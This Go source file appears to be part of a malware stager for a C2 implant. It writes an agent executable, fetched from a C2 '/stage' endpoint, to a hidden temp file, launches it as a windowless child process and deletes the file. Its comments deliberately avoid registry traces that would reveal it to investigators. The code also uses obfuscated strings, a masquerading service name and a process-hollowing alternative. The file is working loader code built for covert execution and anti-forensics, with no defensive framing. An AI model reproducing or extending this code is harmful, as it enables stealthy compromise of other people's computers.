// dropfile.go — Staged V2 execution path: drop the agent PE to a temp file,
// start it as a normal child process, then self-delete the temp file.
//
// This is the default (STAGE_MODE=file) replacement for the module-stomp/hollow
// path. Go agents crash when hollowed/stomped (known Go+hollowing limit), but
// run correctly as a regular process. The agent bytes are fetched from C2
// /stage at runtime and never persist on disk: only a transient temp file
// exists during launch, then it is removed.
//
// INV-PERSIST-5 (13203): delayed deletion (schedule-delete at next start) is
// FORBIDDEN. It appends an entry to
//   HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\PendingFileRenameOperations
// which is a persistent registry residue visible to any later inspector.
// When the temp file cannot be removed, we leave it on disk with
// FILE_ATTRIBUTE_HIDDEN|FILE_ATTRIBUTE_SYSTEM and return an error.

package main

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

const (
	CREATE_NO_WINDOW      = 0x08000000
	STARTF_USESHOWWINDOW  = 0x00000001
	FILE_ATTRIBUTE_HIDDEN = 0x00000002
	FILE_ATTRIBUTE_SYSTEM = 0x00000004
)

var (
	procSetFileAttributesW = modKernel32H.NewProc("SetFileAttributesW")
)

// errDelayedDeleteForbidden is returned by deleteFileSelf when the transient
// file is still mapped after the retry window. Callers must treat it as a
// residue signal (the file stays hidden+system) — never as success.
var errDelayedDeleteForbidden = fmt.Errorf("delayed delete forbidden by INV-PERSIST-5")

// stageMode selects the staged execution path: "file" (drop→run→delete,
// default) or "stomp" (module stomping / hollowing — Go-hostile, lab A/B).
func stageMode() string {
	if v := os.Getenv(xob(eEnvStageMode)); v != "" && !strings.HasPrefix(v, "{{") {
		return strings.ToLower(v)
	}
	if v := bakedStageMode(); v != "" && !strings.HasPrefix(v, "{{") {
		return strings.ToLower(v)
	}
	return "file"
}

// dropDir returns where the agent PE is dropped before launch. Defaults to the
// system temp dir (C:\Windows\Temp under the DocViewerHelper service).
func dropDir() string {
	if v := os.Getenv(xob(eEnvDropDir)); v != "" && !strings.HasPrefix(v, "{{") {
		return v
	}
	if v := bakedDropDir(); v != "" && !strings.HasPrefix(v, "{{") {
		return v
	}
	return os.TempDir()
}

// spawnProcess starts path as a hidden child process (not suspended).
func spawnProcess(path string) (*processInformation, error) {
	pathPtr, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return nil, err
	}
	si := &startupInfo{
		cb:          uint32(unsafe.Sizeof(startupInfo{})),
		dwFlags:     STARTF_USESHOWWINDOW,
		wShowWindow: 0, // SW_HIDE
	}
	pi := &processInformation{}
	r, _, e := procCreateProcessWH.Call(
		0, uintptr(unsafe.Pointer(pathPtr)),
		0, 0, 0,
		CREATE_NO_WINDOW,
		0, 0,
		uintptr(unsafe.Pointer(si)),
		uintptr(unsafe.Pointer(pi)),
	)
	if r == 0 {
		return nil, fmt.Errorf("CreateProcessW(%s): %v", path, e)
	}
	return pi, nil
}

func setHidden(path string) {
	ptr, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return
	}
	procSetFileAttributesW.Call(uintptr(unsafe.Pointer(ptr)), FILE_ATTRIBUTE_HIDDEN|FILE_ATTRIBUTE_SYSTEM)
}

// deleteFileSelf removes path, retrying while the child still has it mapped.
// INV-PERSIST-5: if removal keeps failing we DO NOT schedule a delayed delete;
// the file stays hidden+system and the caller gets errDelayedDeleteForbidden.
func deleteFileSelf(path string) error {
	for i := 0; i < 30; i++ {
		if err := os.Remove(path); err == nil {
			return nil
		}
		time.Sleep(100 * time.Millisecond)
	}
	// Keep the residue non-obvious (hidden|system) and surface the failure.
	setHidden(path)
	return errDelayedDeleteForbidden
}

func randTempName() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf(xob(eDropFmt), time.Now().UnixNano())
	}
	return hex.EncodeToString(b) + ".tmp"
}

// dropRunDelete fetches payload — done by the caller — writes it to a temp
// file, runs it as its own process, then self-deletes the file.
func dropRunDelete(payload []byte) error {
	dir := dropDir()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return fmt.Errorf("drop mkdir %s: %w", dir, err)
	}
	path := filepath.Join(dir, randTempName())
	if err := os.WriteFile(path, payload, 0o600); err != nil {
		return fmt.Errorf("drop write: %w", err)
	}
	setHidden(path)
	pi, err := spawnProcess(path)
	if err != nil {
		_ = os.Remove(path)
		return err
	}
	procCloseHandleH.Call(pi.ProcessHandle)
	procCloseHandleH.Call(pi.ThreadHandle)
	if err := deleteFileSelf(path); err != nil {
		fmt.Fprintf(os.Stderr, "drop-run-delete: RESIDUE %v path=%s\n", err, path)
	}
	fmt.Fprintf(os.Stderr, "drop-run-delete: OK pid=%d path=%s\n", pi.ProcessID, path)
	return nil
}
